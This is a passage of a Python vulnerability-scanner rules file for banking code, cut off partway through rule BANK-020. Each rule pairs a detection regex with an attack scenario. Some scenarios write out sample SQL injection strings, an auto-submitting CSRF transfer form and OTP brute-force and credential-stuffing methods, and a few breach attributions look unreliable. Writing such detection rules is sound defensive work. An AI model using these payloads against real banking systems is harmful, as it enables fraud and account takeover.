#!/usr/bin/env python3
"""
=============================================================================
  BANKING & E-COMMERCE VULNERABILITY SCANNER — DOMAIN-SPECIFIC RULES ENGINE
=============================================================================
  Purpose:
    Specialized vulnerability scanner for Banking and E-commerce codebases.
    Rules target financial fraud, PCI-DSS violations, payment security,
    business logic flaws, and transaction integrity attacks.

  Attack Surface Coverage:
    BANKING  (BANK-001 to BANK-030)
      • PCI-DSS violations (CVV/PAN storage, unencrypted card data)
      • Transaction fraud (race conditions, balance manipulation, IDOR)
      • Authentication bypass (OTP brute force, session fixation, JWT)
      • Credential stuffing indicators, account takeover patterns
      • SWIFT / wire transfer manipulation
      • Audit log tampering, sensitive data in logs
      • Regulatory: PCI-DSS v4, RBI guidelines, PSD2, SOX

    E-COMMERCE  (ECOM-001 to ECOM-030)
      • Payment gateway key exposure (Stripe, PayPal, Braintree, Razorpay)
      • Price / cart / coupon manipulation
      • Webhook signature bypass
      • Order IDOR, mass assignment on order objects
      • Magecart-style third-party script injection vectors
      • Inventory race conditions, loyalty points abuse
      • Refund fraud, negative quantity exploitation
      • Customer PII exposure, GDPR violations

  Compliance Mappings:
    PCI-DSS v4, OWASP Top 10 (2021), OWASP API Security Top 10 (2023),
    MITRE ATT&CK, CWE, NIST CSF, ISO 27001

  Usage:
    python banking_ecommerce_rules_engine.py --target ./src
    python banking_ecommerce_rules_engine.py --target ./src --domain banking
    python banking_ecommerce_rules_engine.py --target ./src --domain ecommerce
    python banking_ecommerce_rules_engine.py --target ./src --format html --output report.html
    python banking_ecommerce_rules_engine.py --list-rules
=============================================================================
"""

import re
import os
import sys
import json
import html
import hashlib
import argparse
import textwrap
from dataclasses import dataclass, field, asdict
from typing import List
from pathlib import Path
from datetime import datetime, timezone


# =============================================================================
# DATA MODELS
# =============================================================================

@dataclass
class RuleMatch:
    rule_id: str
    rule_name: str
    domain: str              # "banking" | "ecommerce" | "shared"
    category: str
    severity: str            # CRITICAL | HIGH | MEDIUM | LOW | INFO
    file_path: str
    line_number: int
    line_content: str
    matched_pattern: str
    description: str
    attack_scenario: str     # Concrete attack example
    remediation: str
    pci_dss: str             # PCI-DSS requirement
    owasp: str
    mitre_attack: str
    cwe: str
    nist_csf: str
    confidence: str
    impact: str = "Unknown"  # Potential security impact


@dataclass
class ScanResult:
    scan_id: str
    target: str
    scan_mode: str
    domain_filter: str
    timestamp: str
    files_scanned: int
    total_findings: int
    critical: int
    high: int
    medium: int
    low: int
    info: int
    findings: List[RuleMatch] = field(default_factory=list)


# =============================================================================
# BANKING RULES  (BANK-001 to BANK-030)
# =============================================================================

BANKING_RULES = [

    # -------------------------------------------------------------------------
    # PCI-DSS DATA STORAGE VIOLATIONS
    # -------------------------------------------------------------------------
    {
        "id": "BANK-001",
        "name": "PCI-DSS Violation — CVV/CVC Stored in Code or DB",
        "domain": "banking",
        "category": "PCI-DSS Violation",
        "severity": "CRITICAL",
        "pattern": r'\b(cvv|cvc|cvv2|cvc2|card_security_code|security_code)\s*[=:]\s*["\']?\d{3,4}["\']?',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".sql", ".json", ".log"],
        "description": (
            "CVV/CVC card verification value found stored in source code, database query, "
            "or log file. PCI-DSS Requirement 3.2.1 explicitly prohibits storing CVV/CVC "
            "after authorization under ANY circumstances — even if encrypted."
        ),
        "attack_scenario": (
            "Attacker with database read access retrieves stored CVVs and combines with "
            "stolen PANs (from other breach) to perform card-not-present (CNP) fraud, "
            "bypassing 3DS authentication. Resulted in Heartland Payment Systems $145M breach."
        ),
        "remediation": (
            "Delete all stored CVV/CVC data immediately. PCI-DSS prohibits this even with "
            "encryption. Never log, cache, or persist CVV after the initial authorization "
            "response. Fail the transaction at input validation if CVV is absent."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.2.1 — Do not store sensitive authentication data post-authorization",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1552.001 – Credentials In Files",
        "cwe": "CWE-312 – Cleartext Storage of Sensitive Information",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-002",
        "name": "PCI-DSS Violation — Full PAN (Card Number) in Plaintext",
        "domain": "banking",
        "category": "PCI-DSS Violation",
        "severity": "CRITICAL",
        "pattern": r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b',
        "flags": 0,
        "file_types": [".py", ".php", ".js", ".java", ".log", ".txt", ".sql", ".json", ".xml"],
        "description": (
            "Potential full Primary Account Number (PAN) — credit/debit card number — "
            "detected. PCI-DSS Requirement 3.3 requires PAN to be masked when displayed "
            "and encrypted at rest with strong cryptography (AES-256). Matches Visa (4xxx), "
            "Mastercard (5xxx), Amex (3xxx), Discover (6xxx) patterns."
        ),
        "attack_scenario": (
            "Attacker exfiltrates log files or DB backups containing plaintext PANs. "
            "Used immediately for CNP fraud or sold on dark web card shops ($5–$50/card). "
            "Target breach: 40M cards stolen from unencrypted POS database."
        ),
        "remediation": (
            "Tokenize PANs using a PCI-validated payment processor (Stripe, Braintree). "
            "Never log or display full PAN — show only last 4 digits. "
            "Encrypt stored PANs with AES-256 and separate key management. "
            "Use PCI-validated Point-to-Point Encryption (P2PE) for card capture."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.3, 3.5 — Protect stored PAN",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1530 – Data from Cloud Storage",
        "cwe": "CWE-312",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-003",
        "name": "PCI-DSS Violation — Card Data Written to Log",
        "domain": "banking",
        "category": "PCI-DSS Violation",
        "severity": "CRITICAL",
        "pattern": r'(log|logger|print|console\.(log|debug|info))\s*[\(].*(card|pan|cvv|expiry|card_number|account_number)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".cs"],
        "description": (
            "Card data (PAN, CVV, expiry) passed to logging functions. "
            "PCI-DSS Req 3.2.1 and 3.3.1: Sensitive authentication data and PAN must "
            "NEVER appear in logs. Logs are often stored without the same security controls "
            "as the primary database."
        ),
        "attack_scenario": (
            "Log aggregation systems (ELK, Splunk, Datadog) ingest plaintext card data. "
            "Developers/analysts with log access can read card details. Log files exported "
            "for debugging become an unprotected card data store."
        ),
        "remediation": (
            "Implement a log scrubber/filter that masks card data before writing. "
            "Use structured logging with explicit field allowlists. "
            "Add automated PAN detection in log pipeline (regex or DLP tool). "
            "Conduct periodic log reviews to detect accidental card data logging."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.2.1, 3.3.1 — Do not log sensitive data",
        "owasp": "A09:2021 – Security Logging and Monitoring Failures",
        "mitre_attack": "T1005 – Data from Local System",
        "cwe": "CWE-532 – Insertion of Sensitive Information into Log File",
        "nist_csf": "PR.DS-01, DE.CM-03",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-004",
        "name": "PCI-DSS Violation — PIN Block Stored or Logged",
        "domain": "banking",
        "category": "PCI-DSS Violation",
        "severity": "CRITICAL",
        "pattern": r'\b(pin_block|pinblock|pin\s*=\s*["\']?\d{4,6}["\']?|encrypted_pin)\b',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".java", ".go", ".c", ".cpp", ".log", ".sql"],
        "description": (
            "PIN block or plaintext PIN found. PCI-DSS Req 3.2.1: PIN and PIN blocks must "
            "never be stored after authorization. PINs must only exist in HSM (Hardware "
            "Security Module) contexts during transmission."
        ),
        "attack_scenario": (
            "Stored PIN blocks with accessible KEK (Key Encryption Key) allow full PIN "
            "recovery. Combined with card cloning, enables ATM cash withdrawal."
        ),
        "remediation": (
            "Process PINs exclusively inside PCI-approved HSMs. Never log PIN blocks. "
            "Use TR-31 key block format for PIN key transport. "
            "Verify PCI PIN Security Requirements compliance."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.2.1, PCI PIN Security Requirements",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1552",
        "cwe": "CWE-312",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },

    # -------------------------------------------------------------------------
    # TRANSACTION INTEGRITY & FRAUD
    # -------------------------------------------------------------------------
    {
        "id": "BANK-005",
        "name": "Transaction Fraud — Balance Check Without DB Lock (Race Condition)",
        "domain": "banking",
        "category": "Transaction Fraud",
        "severity": "CRITICAL",
        "pattern": r'(balance|available_funds|account_balance)\s*>=?\s*\w+[^;]{0,200}(balance|amount)\s*-=',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".cs"],
        "description": (
            "Balance check followed by deduction without database-level locking. "
            "TOCTOU (Time-of-Check-to-Time-of-Use) race condition: concurrent transfers "
            "can both pass the balance check before either deduction commits, "
            "enabling double-spend / overdraft exploitation."
        ),
        "attack_scenario": (
            "Attacker sends 50 simultaneous transfer requests for $100 with a $150 balance. "
            "All 50 read balance=$150, all pass the check, all deduct $100, "
            "resulting in -$4850 balance. Used in multiple digital banking app exploits."
        ),
        "remediation": (
            "Use database-level locking: SELECT ... FOR UPDATE (MySQL/PostgreSQL). "
            "Use atomic operations: UPDATE accounts SET balance = balance - ? "
            "WHERE id = ? AND balance >= ? — check affected_rows == 1. "
            "Use optimistic locking with version fields. "
            "Implement idempotency keys on all transaction endpoints."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2 — Bespoke software security",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1499 – Endpoint Denial of Service",
        "cwe": "CWE-362 – Race Condition",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "BANK-006",
        "name": "Transaction Fraud — IDOR on Account or Transaction ID",
        "domain": "banking",
        "category": "Transaction Fraud",
        "severity": "CRITICAL",
        "pattern": r'(account_id|transaction_id|transfer_id|ledger_id)\s*=\s*(request\.|req\.|params\[|args\[|body\[|query\[)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Financial record retrieved using user-supplied ID without ownership verification. "
            "Insecure Direct Object Reference on banking objects: attacker increments "
            "account_id to view or modify other customers' accounts, transactions, or balances."
        ),
        "attack_scenario": (
            "GET /api/accounts/123/balance — attacker changes to /api/accounts/124/balance "
            "and reads competitor's or victim's balance. Seen in multiple Indian fintech apps "
            "resulting in mass account data exposure."
        ),
        "remediation": (
            "Always enforce ownership: WHERE id = ? AND customer_id = current_user.id. "
            "Use UUIDs instead of sequential IDs. "
            "Log all access to financial records for audit trail (RBI/SOX requirement). "
            "Implement row-level security (RLS) at the database layer."
        ),
        "pci_dss": "PCI-DSS v4 Req 7 — Restrict access to system components",
        "owasp": "A01:2021 – Broken Access Control",
        "mitre_attack": "T1078 – Valid Accounts",
        "cwe": "CWE-639 – Authorization Bypass Through User-Controlled Key",
        "nist_csf": "PR.AC-04",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-007",
        "name": "Transaction Fraud — Negative Amount / Integer Overflow in Transfer",
        "domain": "banking",
        "category": "Transaction Fraud",
        "severity": "CRITICAL",
        "pattern": r'(amount|transfer_amount|debit_amount|credit_amount)\s*=\s*(request\.|req\.|int\(|float\(|Decimal\()',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Transaction amount read directly from user input without validation for "
            "negative values, zero, or overflow. Negative amounts can reverse "
            "a debit into a credit (money creation). Float rounding errors in "
            "financial calculations create exploitable discrepancies."
        ),
        "attack_scenario": (
            "Attacker submits transfer amount = -500.00: debit sender -= -500 means "
            "sender gains $500, while recipient loses $500. "
            "Or: amount = 9999999999.99 causes integer overflow to negative value."
        ),
        "remediation": (
            "Validate amount > 0 and amount <= MAX_TRANSACTION_LIMIT before processing. "
            "Use Decimal/BigDecimal (never float) for monetary values. "
            "Enforce server-side limits — never trust client-submitted amounts. "
            "Implement per-transaction, per-day, and velocity limits at the API gateway."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4 — Prevent common software attacks",
        "owasp": "A04:2021 – Insecure Design",
        "mitre_attack": "T1565 – Data Manipulation",
        "cwe": "CWE-190 – Integer Overflow, CWE-20 – Improper Input Validation",
        "nist_csf": "PR.PS-01",
        "confidence": "MEDIUM",
    },
    {
        "id": "BANK-008",
        "name": "Transaction Fraud — Missing Re-authentication for High-Value Transfer",
        "domain": "banking",
        "category": "Authentication Failure",
        "severity": "HIGH",
        "pattern": r'(transfer|wire|payment|remittance)\s*\([^)]*\)(?![^{]*?(mfa|otp|step_up|re_auth|second_factor|verify_otp))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Wire transfer / payment function called without step-up authentication check. "
            "RBI guidelines, PSD2 Strong Customer Authentication (SCA), and PCI-DSS "
            "require re-authentication for high-value transactions. "
            "Session hijacking gives full transfer capability without OTP."
        ),
        "attack_scenario": (
            "Stolen session cookie after successful login allows unlimited wire transfers "
            "without additional verification. Attacker drains account via multiple "
            "sub-threshold transfers to avoid alerts."
        ),
        "remediation": (
            "Implement step-up authentication (OTP/biometric) for transactions above "
            "configurable threshold (e.g., >$1000). "
            "Enforce PSD2 SCA: possession + knowledge/inherence for every payment. "
            "Require OTP for new beneficiary addition. "
            "Implement transaction signing with device-bound keys."
        ),
        "pci_dss": "PCI-DSS v4 Req 8.4 — MFA for all access",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1078",
        "cwe": "CWE-308 – Use of Single-Factor Authentication",
        "nist_csf": "PR.AC-07",
        "confidence": "LOW",
    },
    {
        "id": "BANK-009",
        "name": "Authentication Failure — Insecure OTP Generation (Non-Crypto Random)",
        "domain": "banking",
        "category": "Authentication Failure",
        "severity": "CRITICAL",
        "pattern": r'(otp|one_time_password|pin_code|verification_code)\s*=\s*(random\.(randint|random|randrange)|Math\.random|rand\(\)|mt_rand)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Banking OTP generated using non-cryptographic random number generator. "
            "Python random, PHP rand(), Math.random() are seeded from system time "
            "and are predictable. 6-digit OTP space is only 1,000,000 values — "
            "with predictable seed, attacker narrows to <100 attempts."
        ),
        "attack_scenario": (
            "Attacker observes multiple OTPs (via phishing or SIM swap) to determine "
            "PRNG state. Predicts next OTP within seconds. "
            "Or: brute-forces 6-digit OTP if rate limiting is absent."
        ),
        "remediation": (
            "Use cryptographically secure PRNG: secrets.token_hex() (Python), "
            "crypto.randomBytes() (Node.js), SecureRandom (Java), "
            "random_bytes() (PHP). "
            "Set OTP expiry to 60-180 seconds. "
            "Implement OTP attempt limiting (max 3 tries) with account lockout. "
            "Use TOTP (RFC 6238) for time-based OTPs."
        ),
        "pci_dss": "PCI-DSS v4 Req 8.3.6 — Strong authentication for OTP",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1110 – Brute Force",
        "cwe": "CWE-338 – Use of Cryptographically Weak PRNG",
        "nist_csf": "PR.AC-07",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-010",
        "name": "Authentication Failure — OTP/PIN Brute Force (No Rate Limiting)",
        "domain": "banking",
        "category": "Authentication Failure",
        "severity": "HIGH",
        "pattern": r'(verify_otp|check_otp|validate_pin|confirm_otp|otp_verify)\s*\([^)]*\)(?![^}]{0,300}(rate_limit|attempt|throttle|lockout|max_try))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "OTP or PIN verification endpoint with no visible rate limiting or attempt counting. "
            "6-digit OTP has only 1,000,000 combinations. Without rate limiting, "
            "brute force completes in minutes. SMS OTP without lockout is an "
            "industry-wide critical vulnerability in digital banking."
        ),
        "attack_scenario": (
            "Attacker knows victim phone number. Triggers OTP SMS to victim's number "
            "(doesn't need to intercept it). Brute-forces the 6-digit code via API "
            "at 1000 req/sec — success in <17 minutes without any lockout."
        ),
        "remediation": (
            "Lock OTP after 3-5 failed attempts. Implement exponential backoff. "
            "Add account-level lockout with manual unlock process. "
            "Rate-limit OTP endpoints: max 1 request/minute per phone number. "
            "Log failed OTP attempts and alert on anomalies (SOC playbook)."
        ),
        "pci_dss": "PCI-DSS v4 Req 8.3.4 — Invalid authentication attempt limits",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1110.001 – Password Guessing",
        "cwe": "CWE-307 – Improper Restriction of Authentication Attempts",
        "nist_csf": "PR.AC-07",
        "confidence": "LOW",
    },
    {
        "id": "BANK-011",
        "name": "Sensitive Data Exposure — Account Number in URL / GET Parameter",
        "domain": "banking",
        "category": "Sensitive Data Exposure",
        "severity": "HIGH",
        "pattern": r'(account_no|account_number|iban|routing_number|sort_code)\s*=\s*(request\.args|req\.query|\$_GET|request\.GET)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Bank account number, IBAN, or routing number passed as URL GET parameter. "
            "GET parameters are logged in web server access logs, browser history, "
            "proxy logs, and CDN logs — creating uncontrolled PII/financial data exposure."
        ),
        "attack_scenario": (
            "URL logged in nginx access.log: GET /transfer?from=1234567890&to=9876543210&amount=5000. "
            "Any system with log access (developers, SIEM, CDN provider) sees account numbers. "
            "Violates GDPR Art. 32, PCI-DSS Req 3.3, RBI data localization guidelines."
        ),
        "remediation": (
            "Always use POST with request body for financial data. "
            "Tokenize account references — never expose raw account numbers in URLs. "
            "Implement log scrubbing/masking in all log pipelines. "
            "Use payment tokens (e.g., Stripe PaymentMethod IDs) instead of raw account numbers."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.3 — Protect displayed PAN",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1005",
        "cwe": "CWE-598 – Use of GET Request Method with Sensitive Query Strings",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-012",
        "name": "Hardcoded Banking Credentials — Payment Gateway / Core Banking Key",
        "domain": "banking",
        "category": "Hardcoded Credentials",
        "severity": "CRITICAL",
        "pattern": r'(payment_key|gateway_key|banking_api_key|core_banking_key|swift_key|settlement_key|clearing_key|encryption_key)\s*=\s*["\'][^"\']{10,}["\']',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".java", ".go", ".js", ".ts", ".php", ".rb", ".conf", ".yml", ".yaml", ".properties"],
        "description": (
            "Banking system API key or encryption key hardcoded in source code. "
            "Exposed via version control (GitHub, GitLab), container images, or "
            "developer workstation compromise. Enables unauthorized access to "
            "core banking systems, payment gateways, or SWIFT messaging infrastructure."
        ),
        "attack_scenario": (
            "Developer accidentally commits core banking API key to public GitHub repo. "
            "Attacker scans GitHub within minutes using truffleHog/git-secrets. "
            "Uses key to initiate fraudulent NEFT/RTGS transactions directly via CBS API. "
            "Bangladesh Bank $81M SWIFT heist involved compromised credentials."
        ),
        "remediation": (
            "Immediately rotate all exposed keys. "
            "Store all keys in HSM or secrets manager (HashiCorp Vault, AWS KMS). "
            "Use mutual TLS (mTLS) for core banking system integration. "
            "Implement GitLeaks/Trufflehog in pre-commit hooks and CI/CD pipeline. "
            "Apply principle of least privilege to all API keys."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.6 — Key management procedures",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1552.001",
        "cwe": "CWE-798 – Use of Hard-coded Credentials",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-013",
        "name": "Audit Log Tampering — Financial Transaction Log Deletion",
        "domain": "banking",
        "category": "Audit Log Integrity",
        "severity": "HIGH",
        "pattern": r'(DELETE|TRUNCATE|DROP)\s+(FROM\s+)?(transaction_log|audit_log|financial_log|payment_log|ledger_log|event_log)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".java", ".go", ".sql", ".rb"],
        "description": (
            "SQL DELETE/TRUNCATE against financial audit or transaction log tables. "
            "SOX compliance and RBI guidelines mandate immutable audit trails for "
            "all financial transactions. Log tampering is a forensic red flag for "
            "insider fraud and covers tracks for unauthorized transactions."
        ),
        "attack_scenario": (
            "Insider fraud: employee processes fraudulent reversal, then deletes "
            "the audit log entry to conceal the transaction. "
            "External attacker with DB write access erases evidence of data exfiltration."
        ),
        "remediation": (
            "Implement append-only audit logs (WORM storage, blockchain-anchored logs). "
            "Remove DELETE/UPDATE privileges on audit tables from application users. "
            "Use database triggers to block modification of committed audit records. "
            "Ship logs to immutable SIEM in real-time (Splunk, Azure Sentinel)."
        ),
        "pci_dss": "PCI-DSS v4 Req 10 — Log and monitor all access to system components",
        "owasp": "A09:2021 – Security Logging and Monitoring Failures",
        "mitre_attack": "T1070 – Indicator Removal",
        "cwe": "CWE-778 – Insufficient Logging",
        "nist_csf": "DE.CM-03, PR.PT-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-014",
        "name": "CSRF — Fund Transfer Endpoint Unprotected",
        "domain": "banking",
        "category": "CSRF",
        "severity": "CRITICAL",
        "pattern": r'(@app\.route|router\.(post|put))\s*\([^)]*/(transfer|payment|wire|remit|send_money|pay)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".js", ".ts", ".php", ".rb"],
        "description": (
            "Fund transfer API endpoint defined without visible CSRF protection. "
            "Banking CSRF: attacker embeds an img or form on a malicious page that "
            "silently initiates a wire transfer when an authenticated banking customer "
            "visits the page. Historically caused millions in losses."
        ),
        "attack_scenario": (
            "Victim is logged into bank in Tab A. Opens malicious link from phishing email. "
            "<form action='https://bank.com/transfer' method='POST'> auto-submits. "
            "Bank processes transfer using victim's valid session cookie. "
            "ING Direct and multiple US banks were affected by banking CSRF."
        ),
        "remediation": (
            "Implement CSRF tokens on ALL state-changing requests (SynchronizerTokenPattern). "
            "Enforce SameSite=Strict on session cookies. "
            "Validate Origin and Referer headers for all financial requests. "
            "Require re-authentication (OTP) for every fund transfer regardless of CSRF protection."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4 — CSRF protection",
        "owasp": "A01:2021 – Broken Access Control",
        "mitre_attack": "T1189",
        "cwe": "CWE-352 – Cross-Site Request Forgery",
        "nist_csf": "PR.PS-01",
        "confidence": "LOW",
    },
    {
        "id": "BANK-015",
        "name": "SQL Injection — Financial Query with User Input",
        "domain": "banking",
        "category": "SQL Injection",
        "severity": "CRITICAL",
        "pattern": r'(SELECT|UPDATE|INSERT|DELETE)\s+.*(balance|transaction|account|ledger|payment)[^;]*(%s|f["\']|format\(|\+\s*["\'])',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".java", ".go", ".rb"],
        "description": (
            "SQL query on financial table (balance, transaction, account) constructed "
            "with string concatenation or format strings — SQL injection risk. "
            "In banking context, SQL injection enables balance manipulation, "
            "unauthorized fund transfer, and complete database compromise."
        ),
        "attack_scenario": (
            "GET /balance?account=1234' OR '1'='1 returns all account balances. "
            "UPDATE accounts SET balance=9999999 WHERE id=1234'-- "
            "Bank of America, multiple credit unions lost millions to SQLi-enabled fraud."
        ),
        "remediation": (
            "Use parameterized queries EXCLUSIVELY for all financial database operations. "
            "Apply least-privilege DB accounts: no DROP/CREATE on financial tables. "
            "Enable WAF rules for SQLi on banking endpoints. "
            "Conduct quarterly SQLi testing of all financial APIs (PCI-DSS requirement)."
        ),
        "pci_dss": "PCI-DSS v4 Req 6.2.4 — Protection against injection attacks",
        "owasp": "A03:2021 – Injection",
        "mitre_attack": "T1190",
        "cwe": "CWE-89",
        "nist_csf": "PR.PS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-016",
        "name": "Insecure Communication — Financial Data over HTTP",
        "domain": "banking",
        "category": "Insecure Communication",
        "severity": "CRITICAL",
        "pattern": r'http://[^"\']*\.(bank|finance|payment|transfer|loan|credit|debit|wallet)',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb", ".conf", ".yml", ".json"],
        "description": (
            "Financial service endpoint called over HTTP (not HTTPS). "
            "Banking data transmitted in cleartext is vulnerable to network eavesdropping, "
            "ARP spoofing, and Wi-Fi interception. "
            "PCI-DSS mandates TLS 1.2+ for ALL cardholder data transmissions."
        ),
        "attack_scenario": (
            "Customer on coffee shop Wi-Fi: attacker performs ARP poisoning, "
            "intercepts HTTP banking traffic, captures session cookies, account numbers. "
            "Man-in-the-browser attack injects malicious transfer instructions."
        ),
        "remediation": (
            "Enforce HTTPS for ALL endpoints (HTTP Strict Transport Security header). "
            "Use TLS 1.3 minimum (TLS 1.2 acceptable with PCI-approved cipher suites). "
            "Implement HSTS with includeSubDomains and preload. "
            "Block HTTP at load balancer — redirect all HTTP to HTTPS (301 permanent)."
        ),
        "pci_dss": "PCI-DSS v4 Req 4.2.1 — Strong cryptography for data in transit",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1557 – Adversary-in-the-Middle",
        "cwe": "CWE-319 – Cleartext Transmission of Sensitive Information",
        "nist_csf": "PR.DS-02",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-017",
        "name": "Credential Stuffing — No Account Lockout on Login",
        "domain": "banking",
        "category": "Credential Attack",
        "severity": "HIGH",
        "pattern": r'(def\s+login|function\s+login|app\.post\s*\(["\']\/login|router\.post\s*\(["\']\/auth)(?![^}]{0,500}(lockout|rate_limit|attempt|max_try|throttle))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".php", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Banking login endpoint without visible account lockout or rate limiting. "
            "Credential stuffing attacks use breached username/password combos "
            "from other sites (Collection #1-5: 2B+ credentials) to test banking logins. "
            "Banking apps without lockout are primary targets."
        ),
        "attack_scenario": (
            "Attacker purchases 10M credential pairs for $50 on dark web. "
            "Uses Sentry MBA or SilverBullet to test against banking login API "
            "at 10,000 req/min with residential proxy rotation. "
            "Typical 0.1–2% hit rate = 10,000–200,000 compromised banking accounts."
        ),
        "remediation": (
            "Lock account after 5 consecutive failed logins (configurable). "
            "Implement CAPTCHA after 3 failures. "
            "Use risk-based authentication (device fingerprint, geo-velocity checks). "
            "Integrate HaveIBeenPwned API to block known-breached passwords. "
            "Monitor for distributed credential stuffing (many IPs, same accounts)."
        ),
        "pci_dss": "PCI-DSS v4 Req 8.3.4",
        "owasp": "A07:2021 – Identification and Authentication Failures",
        "mitre_attack": "T1110.004 – Credential Stuffing",
        "cwe": "CWE-307",
        "nist_csf": "PR.AC-07",
        "confidence": "LOW",
    },
    {
        "id": "BANK-018",
        "name": "Open Banking — Unvalidated API Scope / Missing Authorization",
        "domain": "banking",
        "category": "API Authorization",
        "severity": "HIGH",
        "pattern": r'(open_banking|psd2|account_info|payment_initiation|aisp|pisp)\s*[=(](?![^)]{0,200}(scope|permission|consent|authorize))',
        "flags": re.IGNORECASE | re.DOTALL,
        "file_types": [".py", ".js", ".ts", ".java", ".go", ".rb"],
        "description": (
            "Open Banking / PSD2 API function without visible scope validation. "
            "PSD2 requires explicit customer consent with granular scopes (AISP/PISP). "
            "Missing scope validation lets third-party apps exceed their consented permissions "
            "— reading accounts they weren't authorized for, or initiating unauthorized payments."
        ),
        "attack_scenario": (
            "Malicious TPP (Third Party Provider) app registered for AISP scope (read-only) "
            "makes PISP payment initiation calls without scope check. "
            "Bank processes payment because OAuth token exists, ignoring scope mismatch."
        ),
        "remediation": (
            "Validate OAuth scope on every API call (AISP vs PISP vs CBPII). "
            "Implement consent management: store consent object with approved scopes, "
            "expiry, and account list. Validate each API call against the consent record. "
            "Follow UK Open Banking Security Profile and FAPI (Financial-grade API) spec."
        ),
        "pci_dss": "N/A — PSD2/Open Banking regulation",
        "owasp": "OWASP API3:2023 – Broken Object Property Level Authorization",
        "mitre_attack": "T1078",
        "cwe": "CWE-863 – Incorrect Authorization",
        "nist_csf": "PR.AC-04",
        "confidence": "MEDIUM",
    },
    {
        "id": "BANK-019",
        "name": "Weak Encryption — Financial Data with DES/3DES/RC4",
        "domain": "banking",
        "category": "Cryptographic Failure",
        "severity": "HIGH",
        "pattern": r'\b(DES|3DES|TripleDES|RC4|RC2|Blowfish)\b',
        "flags": re.IGNORECASE,
        "file_types": [".py", ".java", ".go", ".js", ".c", ".cpp", ".cs", ".rb"],
        "description": (
            "Deprecated encryption algorithm (DES, 3DES, RC4, RC2) used for financial data. "
            "DES (56-bit) broken in 22 hours. 3DES deprecated by NIST (2023). RC4 completely "
            "broken. PCI-DSS v4 prohibits these algorithms for cardholder data protection."
        ),
        "attack_scenario": (
            "ATM network using 3DES for PIN encryption — Meet-in-the-Middle attack "
            "reduces effective security to 112 bits (marginal). "
            "Historically used in POS systems compromised via Sweet32 birthday attack."
        ),
        "remediation": (
            "Migrate to AES-256-GCM for symmetric encryption. "
            "Use RSA-4096 or ECC-521 for asymmetric operations. "
            "Use AES-CMAC or HMAC-SHA256 for MACs. "
            "Follow NIST SP 800-131A for algorithm transitions."
        ),
        "pci_dss": "PCI-DSS v4 Req 3.5.1 — Strong cryptography for stored data",
        "owasp": "A02:2021 – Cryptographic Failures",
        "mitre_attack": "T1040",
        "cwe": "CWE-326 – Inadequate Encryption Strength",
        "nist_csf": "PR.DS-01",
        "confidence": "HIGH",
    },
    {
        "id": "BANK-020",
        "name": "Session Security — Missing Secure/HttpOnly on Banking Session Cookie",
        "domain": "banking",
        "category": "Session Security",
        "severity": "HIGH",
